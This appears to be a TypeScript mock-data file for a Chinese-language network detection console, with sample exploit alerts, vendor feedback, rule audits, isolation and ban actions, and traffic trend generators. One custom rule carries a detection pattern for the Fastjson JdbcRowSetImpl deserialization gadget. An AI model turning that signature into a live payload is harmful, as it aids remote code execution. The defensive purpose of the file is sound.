    ruleId: 'RULE-1003',
    ruleName: 'OpenSSH regreSSHion 异常认证超时竞争检测',
    alertType: '内存破坏探测',
    ruleAction: 'ALERT',
    blockResult: '仅告警',
    srcIp: '198.51.100.77',
    srcPort: 41209,
    dstIp: '10.10.6.32',
    dstPort: 22,
    dstHost: 'bastion-jump-02',
    hasAgent: true,
    status: 'pending',
    banned: false,
    isolated: false,
    payloadSnippet:
      'SSH-2.0-libssh_0.10 | 连续触发 38 次 SIGALRM 竞争窗口探测',
  },
];

export const INITIAL_VENDOR_FEEDBACK: VendorFeedbackRecord[] = [
  {
    id: 'FB-2026-031',
    type: 'missing_rule',
    vulnName: 'Ivanti Connect Secure 栈缓冲区溢出漏洞',
    cve: 'CVE-2025-0282',
    scope: '公网 SSL VPN 集群（2 台网关设备）',
    description: '漏洞扫描已识别为关键漏洞，但情报库暂无对应 WAF/IPS 检测规则，申请厂商补充特征。',
    reporter: '林致远',
    createdAt: '2026-11-25 14:20:00',
    status: 'supplemented',
  },
  {
    id: 'FB-2026-030',
    type: 'false_positive',
    vulnName: 'Apache Tomcat 路径穿越远程代码执行漏洞',
    cve: 'CVE-2025-24813',
    ruleId: 'RULE-1002',
    ruleName: 'Apache Tomcat 路径穿越与任意文件写入检测',
    alertId: 'EXP-2026-8836',
    scope: '内部业务接口 PUT 断点续传',
    description: '大文件分片上传携带 Content-Range 头时偶发误报，建议收紧 .session 路径校验条件。',
    reporter: '陈思远',
    createdAt: '2026-11-26 13:05:11',
    status: 'submitted',
  },
  {
    id: 'FB-2026-029',
    type: 'missing_rule',
    vulnName: 'Kubernetes Ingress-NGINX 注解注入漏洞',
    cve: 'CVE-2025-1974',
    scope: '华东生产 K8s ACK 集群',
    description: '新披露关键漏洞，需补充 Admission Webhook 与入口流量侧检测特征。',
    reporter: '周明轩',
    createdAt: '2026-11-24 10:12:45',
    status: 'completed',
  },
];

export const INITIAL_RULE_AUDITS: RuleAuditRecord[] = [
  {
    id: 'AUD-505',
    ruleKind: 'custom',
    category: 'generate',
    ruleId: 'CUST-2026-05',
    ruleName: 'Fastjson autoType 绕过远程代码执行漏洞',
    vulnName: '隔离受害主机 · any → 10.20.8.14:any',
    cve: 'EXP-2026-8839',
    afterAction: 'BLOCK',
    operation: '新增自定义规则',
    detail: '联动处置生成（旁路隔离受害主机 10.20.8.14）',
    operator: '林致远',
    timestamp: '2026-11-26 14:01:45',
    result: '成功',
  },
  {
    id: 'AUD-506',
    ruleKind: 'custom',
    category: 'generate',
    ruleId: 'CUST-2026-03',
    ruleName: 'Fastjson autoType 绕过远程代码执行漏洞',
    vulnName: '封禁源IP · 103.85.24.91 → any:any',
    cve: 'EXP-2026-8839',
    afterAction: 'BLOCK',
    operation: '新增自定义规则',
    detail: '联动处置生成（旁路封禁源 IP 103.85.24.91，附带 1 条特征）',
    operator: '林致远',
    timestamp: '2026-11-26 14:01:22',
    result: '成功',
  },
  {
    id: 'AUD-507',
    ruleKind: 'custom',
    category: 'generate',
    ruleId: 'CUST-2026-02',
    ruleName: '水平扫描行为',
    vulnName: '隔离受害主机 · any → 10.254.239.50:any',
    cve: '联动处置生成',
    afterAction: 'BLOCK',
    operation: '新增自定义规则',
    detail: '扫描探测联动隔离目标主机 10.254.239.50',
    operator: '周明轩',
    timestamp: '2026-11-26 13:57:24',
    result: '成功',
  },
  {
    id: 'AUD-508',
    ruleKind: 'custom',
    category: 'generate',
    ruleId: 'CUST-2026-01',
    ruleName: '水平扫描行为',
    vulnName: '封禁源IP · 10.10.10.50 → any:any',
    cve: '联动处置生成',
    afterAction: 'BLOCK',
    operation: '新增自定义规则',
    detail: '扫描探测联动封禁源 IP 10.10.10.50',
    operator: '周明轩',
    timestamp: '2026-11-26 13:57:10',
    result: '成功',
  },
  {
    id: 'AUD-509',
    ruleKind: 'custom',
    category: 'generate',
    ruleId: 'CUST-2026-04',
    ruleName: 'PAN-OS GlobalProtect 远程命令注入漏洞',
    vulnName: '封禁源IP · 185.220.101.44 → any:any',
    cve: 'EXP-2026-8835',
    afterAction: 'BLOCK',
    operation: '新增自定义规则',
    detail: '联动处置生成（旁路封禁源 IP 185.220.101.44）',
    operator: '陈思远',
    timestamp: '2026-11-26 11:46:18',
    result: '成功',
  },
  {
    id: 'AUD-502',
    ruleKind: 'detection',
    category: 'change',
    ruleId: 'RULE-1001',
    ruleName: 'PAN-OS GlobalProtect 未授权命令注入检测',
    vulnName: 'PAN-OS GlobalProtect 远程命令注入漏洞',
    cve: 'CVE-2024-3400',
    beforeAction: 'ALERT',
    afterAction: 'BLOCK',
    operation: '变更动作',
    operator: '林致远',
    timestamp: '2026-11-26 10:18:02',
    result: '成功',
  },
  {
    id: 'AUD-501',
    ruleKind: 'detection',
    category: 'generate',
    ruleId: 'RULE-1004',
    ruleName: 'Fastjson JNDI 远程类加载反序列化利用检测',
    vulnName: 'Fastjson autoType 绕过远程代码执行漏洞',
    cve: 'CVE-2022-25845',
    afterAction: 'BLOCK',
    operation: '生成规则',
    operator: '林致远',
    timestamp: '2026-11-26 08:30:19',
    result: '成功',
  },
  {
    id: 'AUD-503',
    ruleKind: 'detection',
    category: 'change',
    ruleId: 'RULE-1006',
    ruleName: 'Redis 未授权主从复制模块加载检测',
    vulnName: 'Redis 4.x/5.x 主从复制远程代码执行风险',
    cve: 'CVE-2022-0543',
    beforeAction: 'ALERT',
    afterAction: 'PASS',
    operation: '停用规则',
    operator: '周明轩',
    timestamp: '2026-11-25 17:42:30',
    result: '成功',
  },
  {
    id: 'AUD-504',
    ruleKind: 'detection',
    category: 'generate',
    ruleId: 'RULE-1002',
    ruleName: 'Apache Tomcat 路径穿越与任意文件写入检测',
    vulnName: 'Apache Tomcat 路径穿越远程代码执行漏洞',
    cve: 'CVE-2025-24813',
    afterAction: 'ALERT',
    operation: '生成规则',
    operator: '陈思远',
    timestamp: '2026-11-25 09:18:22',
    result: '成功',
  },
];

export const INITIAL_RESPONSE_EXECUTIONS: ResponseExecutionRecord[] = [
  {
    id: 'RSP-301',
    alertId: 'EXP-2026-8839',
    vulnName: 'Fastjson autoType 绕过远程代码执行漏洞',
    method: 'agent_microseg',
    targetIp: '10.20.8.14',
    targetHost: 'prod-pay-core-01',
    actionLabel: 'Agent 微隔离',
    operator: '林致远',
    executedAt: '2026-11-26 14:01:05',
    status: 'success',
  },
  {
    id: 'RSP-302',
    alertId: 'EXP-2026-8835',
    vulnName: 'PAN-OS GlobalProtect 远程命令注入漏洞',
    method: 'bypass_ban_src',
    targetIp: '185.220.101.44',
    actionLabel: '旁路封禁源 IP',
    operator: '林致远',
    executedAt: '2026-11-26 11:46:18',
    status: 'success',
  },
  {
    id: 'RSP-303',
    alertId: 'EXP-2026-8838',
    vulnName: 'OpenSSH 信号处理竞争条件远程代码执行漏洞',
    method: 'bypass_isolate_dst',
    targetIp: '10.10.6.31',
    targetHost: 'bastion-jump-01',
    actionLabel: '旁路隔离受害主机',
    operator: '陈思远',
    executedAt: '2026-11-26 13:51:09',
    status: 'failed',
    failureReason: '旁路阻断接口响应超时（错误码 NDR-504：与网关 MAC ARP 探测无回包），请核对阻断口链路状态后重试。',
  },
  {
    id: 'RSP-304',
    alertId: 'EXP-2026-8834',
    vulnName: 'OpenSSH 信号处理竞争条件远程代码执行漏洞',
    method: 'agent_microseg',
    targetIp: '10.10.6.32',
    targetHost: 'bastion-jump-02',
    actionLabel: 'Agent 微隔离',
    operator: '周明轩',
    executedAt: '2026-11-26 10:20:44',
    status: 'unknown',
    failureReason: '策略已下发至 Agent 队列，但 15 秒内未收到终端回执，执行结果未知。',
  },
];

export const EXPLOIT_TREND_BY_RANGE: Record<'today' | '24h' | '7d' | '30d', TrafficTrendPoint[]> = {
  today: [
    { time: '00:00', trafficMb: 12, alerts: 3, blocks: 2 },
    { time: '03:00', trafficMb: 9, alerts: 2, blocks: 1 },
    { time: '06:00', trafficMb: 14, alerts: 5, blocks: 4 },
    { time: '09:00', trafficMb: 28, alerts: 11, blocks: 8 },
    { time: '11:00', trafficMb: 36, alerts: 15, blocks: 12 },
    { time: '13:00', trafficMb: 42, alerts: 19, blocks: 14 },
    { time: '14:30', trafficMb: 31, alerts: 13, blocks: 10 },
  ],
  '24h': [
    { time: '16:00', trafficMb: 22, alerts: 8, blocks: 6 },
    { time: '20:00', trafficMb: 38, alerts: 16, blocks: 13 },
    { time: '00:00', trafficMb: 18, alerts: 6, blocks: 5 },
    { time: '04:00', trafficMb: 44, alerts: 21, blocks: 18 },
    { time: '08:00', trafficMb: 26, alerts: 10, blocks: 7 },
    { time: '12:00', trafficMb: 34, alerts: 14, blocks: 11 },
    { time: '15:00', trafficMb: 48, alerts: 24, blocks: 19 },
  ],
  '7d': [
    { time: '11-20', trafficMb: 120, alerts: 32, blocks: 24 },
    { time: '11-21', trafficMb: 145, alerts: 41, blocks: 33 },
    { time: '11-22', trafficMb: 112, alerts: 28, blocks: 21 },
    { time: '11-23', trafficMb: 190, alerts: 54, blocks: 45 },
    { time: '11-24', trafficMb: 168, alerts: 47, blocks: 39 },
    { time: '11-25', trafficMb: 210, alerts: 63, blocks: 52 },
    { time: '11-26', trafficMb: 184, alerts: 49, blocks: 41 },
  ],
  '30d': [
    { time: 'W1', trafficMb: 680, alerts: 182, blocks: 144 },
    { time: 'W2', trafficMb: 810, alerts: 215, blocks: 179 },
    { time: 'W3', trafficMb: 740, alerts: 196, blocks: 161 },
    { time: 'W4', trafficMb: 920, alerts: 264, blocks: 220 },
  ],
};

export const GLOBAL_NDR_TREND_BY_RANGE: Record<
  '1d' | '7d' | '30d',
  {
    summary: { trafficLabel: string; alertsLabel: string; blocksLabel: string };
    points: TrafficTrendPoint[];
  }
> = {
  '1d': {
    summary: { trafficLabel: '7.0万 MB', alertsLabel: '4.9万 次', blocksLabel: '2950.7万 次' },
    points: [
      { time: '16:45', trafficMb: 1.4, alerts: 0.4, blocks: 165 },
      { time: '18:30', trafficMb: 1.2, alerts: 0.3, blocks: 152 },
      { time: '19:45', trafficMb: 3.1, alerts: 1.2, blocks: 410 },
      { time: '21:46', trafficMb: 1.3, alerts: 0.5, blocks: 190 },
      { time: '00:16', trafficMb: 2.9, alerts: 1.1, blocks: 388 },
      { time: '02:46', trafficMb: 3.8, alerts: 1.5, blocks: 495 },
      { time: '05:16', trafficMb: 1.5, alerts: 0.4, blocks: 174 },
      { time: '07:46', trafficMb: 1.8, alerts: 0.6, blocks: 210 },
      { time: '10:16', trafficMb: 2.4, alerts: 0.9, blocks: 325 },
      { time: '12:46', trafficMb: 3.5, alerts: 1.4, blocks: 462 },
      { time: '15:16', trafficMb: 4.3, alerts: 1.8, blocks: 540 },
    ],
  },
  '7d': {
    summary: { trafficLabel: '46.2万 MB', alertsLabel: '31.8万 次', blocksLabel: '1.86亿 次' },
    points: [
      { time: '11-20', trafficMb: 5.4, alerts: 3.6, blocks: 2140 },
      { time: '11-21', trafficMb: 6.8, alerts: 4.9, blocks: 2680 },
      { time: '11-22', trafficMb: 5.1, alerts: 3.2, blocks: 1920 },
      { time: '11-23', trafficMb: 7.9, alerts: 5.8, blocks: 3120 },
      { time: '11-24', trafficMb: 6.4, alerts: 4.4, blocks: 2540 },
      { time: '11-25', trafficMb: 8.2, alerts: 6.1, blocks: 3450 },
      { time: '11-26', trafficMb: 7.0, alerts: 4.9, blocks: 2950 },
    ],
  },
  '30d': {
    summary: { trafficLabel: '189.4万 MB', alertsLabel: '124.5万 次', blocksLabel: '7.42亿 次' },
    points: [
      { time: '11-01', trafficMb: 42, alerts: 24, blocks: 14200 },
      { time: '11-06', trafficMb: 51, alerts: 31, blocks: 18600 },
      { time: '11-11', trafficMb: 64, alerts: 42, blocks: 23400 },
      { time: '11-16', trafficMb: 48, alerts: 29, blocks: 17100 },
      { time: '11-21', trafficMb: 59, alerts: 37, blocks: 21900 },
      { time: '11-26', trafficMb: 68, alerts: 44, blocks: 25800 },
    ],
  },
};

function buildTrafficTrendBuckets(days: 1 | 7 | 30): TrafficTrendBucket[] {
  const anchorMs = new Date('2026-12-11T16:00:00+08:00').getTime();
  const bucketCount = days === 1 ? 48 : days === 7 ? 42 : 60;
  const intervalMinutes = days === 1 ? 30 : days === 7 ? 240 : 720;
  const intervalMs = intervalMinutes * 60 * 1000;
  const startMs = anchorMs - bucketCount * intervalMs;

  const formatOffsetIso = (ms: number) => {
    const shanghaiMs = ms + 8 * 3600 * 1000;
    const d = new Date(shanghaiMs);
    const pad = (n: number) => String(n).padStart(2, '0');
    return `${d.getUTCFullYear()}-${pad(d.getUTCMonth() + 1)}-${pad(d.getUTCDate())}T${pad(
      d.getUTCHours()
    )}:${pad(d.getUTCMinutes())}:00+08:00`;
  };

  return Array.from({ length: bucketCount }, (_, idx) => {
    const firstMs = startMs + idx * intervalMs;
    const latestMs = firstMs + intervalMs;
    const hourOfDay = new Date(firstMs + 8 * 3600 * 1000).getUTCHours();
    const diurnal =
      hourOfDay >= 9 && hourOfDay <= 18
        ? 1.35 + Math.sin(((hourOfDay - 9) / 9) * Math.PI) * 0.45
        : hourOfDay >= 19 && hourOfDay <= 23
        ? 0.95
        : 0.52;
    const wave = 0.86 + Math.sin(idx * 0.65) * 0.24 + Math.cos(idx * 0.31) * 0.14;
    const spike = idx % 11 === 7 ? 1.45 : idx % 17 === 4 ? 1.25 : 1;
    const baseTraffic = days === 1 ? 28.4 : days === 7 ? 186.5 : 540.0;
    const traffic = Number((baseTraffic * diurnal * wave * spike).toFixed(1));
    const baseAlerts = days === 1 ? 6 : days === 7 ? 28 : 74;
    const alerts = Math.max(
      1,
      Math.round(baseAlerts * (0.72 + Math.abs(Math.sin(idx * 0.83)) * 0.85) * (spike > 1 ? 1.4 : 1))
    );
    const suppressRatio = 0.58 + (Math.abs(Math.cos(idx * 0.47)) * 0.26);
    const alerts_suppressed = Math.min(alerts, Math.max(0, Math.round(alerts * suppressRatio)));

    return {
      first_time: formatOffsetIso(firstMs),
      latest_time: formatOffsetIso(latestMs),
      traffic,
      alerts,
      alerts_suppressed,
    };
  });
}

export const NDR_TRAFFIC_TREND_BUCKETS: Record<1 | 7 | 30, TrafficTrendBucket[]> = {
  1: buildTrafficTrendBuckets(1),
  7: buildTrafficTrendBuckets(7),
  30: buildTrafficTrendBuckets(30),
};

export const INITIAL_LIVE_RISK_EVENTS: LiveRiskEvent[] = [
  {
    id: 'LIVE-01',
    scenario: 'exploit',
    label: 'PAN-OS 远程命令注入利用',
    src: '185.220.101.44:54120',
    dst: '10.10.2.15:443',
    srcIp: '185.220.101.44',
    dstIp: '10.10.2.15',
    time: '14:12',
  },
  {
    id: 'LIVE-02',
    scenario: 'scan',
    label: '水平扫描行为',
    src: '10.10.10.50:34355',
    dst: '10.254.239.50:161',
    srcIp: '10.10.10.50',
    dstIp: '10.254.239.50',
    time: '13:56',
  },
  {
    id: 'LIVE-03',
    scenario: 'exploit',
    label: 'Apache Tomcat 路径穿越利用',
    src: '45.142.157.173:49201',
    dst: '10.20.4.21:8080',
    srcIp: '45.142.157.173',
    dstIp: '10.20.4.21',
    time: '14:08',
  },
  {
    id: 'LIVE-04',
    scenario: 'scan',
    label: '水平扫描行为',
    src: '10.10.10.50:34355',
    dst: '10.143.103.33:14330',
    srcIp: '10.10.10.50',
    dstIp: '10.143.103.33',
    time: '13:56',
  },
  {
    id: 'LIVE-05',
    scenario: 'scan',
    label: '垂直扫描行为',
    src: '192.168.42.19:51204',
    dst: '10.60.66.24:8080',
    srcIp: '192.168.42.19',
    dstIp: '10.60.66.24',
    time: '13:55',
  },
  {
    id: 'LIVE-06',
    scenario: 'exploit',
    label: 'Spring Cloud Gateway SpEL 注入',
    src: '10.30.14.88:51190',
    dst: '10.20.4.11:9000',
    srcIp: '10.30.14.88',
    dstIp: '10.20.4.11',
    time: '13:34',
  },
];

export const INITIAL_CUSTOM_POLICY_RULES: CustomPolicyRule[] = [
  {
    id: 'CUST-2026-01',
    name: '水平扫描行为',
    action: 'BLOCK',
    protocol: 'tcp',
    srcIp: '10.10.10.50',
    dstIp: 'any',
    dstPort: 'any',
    policyType: 'ban_src_ip',
    features: [],
    source: '联动处置生成',
    createdAt: '2026-11-26 13:57:10',
    updatedAt: '2026-11-26 13:57:10',
  },
  {
    id: 'CUST-2026-02',
    name: '水平扫描行为',
    action: 'BLOCK',
    protocol: 'tcp',
    srcIp: 'any',
    dstIp: '10.254.239.50',
    dstPort: 'any',
    policyType: 'isolate_dst_host',
    features: [],
    source: '联动处置生成',
    createdAt: '2026-11-26 13:57:24',
    updatedAt: '2026-11-26 13:57:24',
  },
  {
    id: 'CUST-2026-03',
    name: 'Fastjson autoType 绕过远程代码执行漏洞',
    action: 'BLOCK',
    protocol: 'tcp',
    srcIp: '103.85.24.91',
    dstIp: 'any',
    dstPort: 'any',
    policyType: 'ban_src_ip',
    features: [
      { id: 'ft-1', field: 'payload', pattern: '@type":"com.sun.rowset.JdbcRowSetImpl' },
    ],
    source: '联动处置生成',
    linkedAlertId: 'EXP-2026-8839',
    createdAt: '2026-11-26 14:01:22',
    updatedAt: '2026-11-26 14:01:22',
  },
  {
    id: 'CUST-2026-04',
    name: 'PAN-OS GlobalProtect 远程命令注入漏洞',
    action: 'BLOCK',
    protocol: 'tcp',
    srcIp: '185.220.101.44',
    dstIp: 'any',
    dstPort: 'any',
    policyType: 'ban_src_ip',
    features: [],
    source: '联动处置生成',
    linkedAlertId: 'EXP-2026-8835',
    createdAt: '2026-11-26 11:46:18',
    updatedAt: '2026-11-26 11:46:18',
  },
  {
    id: 'CUST-2026-05',
    name: 'Fastjson autoType 绕过远程代码执行漏洞',
    action: 'BLOCK',
    protocol: 'tcp',
    srcIp: 'any',
    dstIp: '10.20.8.14',
    dstPort: 'any',
    policyType: 'isolate_dst_host',
    features: [],
    source: '联动处置生成',
    linkedAlertId: 'EXP-2026-8839',
    createdAt: '2026-11-26 14:01:45',
    updatedAt: '2026-11-26 14:01:45',
  },
];

/** 校验 IPv4 是否属于指定 /24 网段（如 10.60.66.10 属于 10.60.66.0/24） */
export function isIpInSlash24(ip: string, cidr24: string): boolean {
  const [network] = cidr24.split('/');
  if (!network) return false;
  const ipParts = ip.trim().split('.');
  const netParts = network.trim().split('.');
  if (ipParts.length !== 4 || netParts.length !== 4) return false;
  return (
    ipParts[0] === netParts[0] &&
    ipParts[1] === netParts[1] &&
    ipParts[2] === netParts[2]
  );
}

export function formatNowTimestamp(): string {
  const now = new Date();
  const pad = (n: number) => String(n).padStart(2, '0');
  return `${now.getFullYear()}-${pad(now.getMonth() + 1)}-${pad(now.getDate())} ${pad(
    now.getHours()
  )}:${pad(now.getMinutes())}:${pad(now.getSeconds())}`;
}
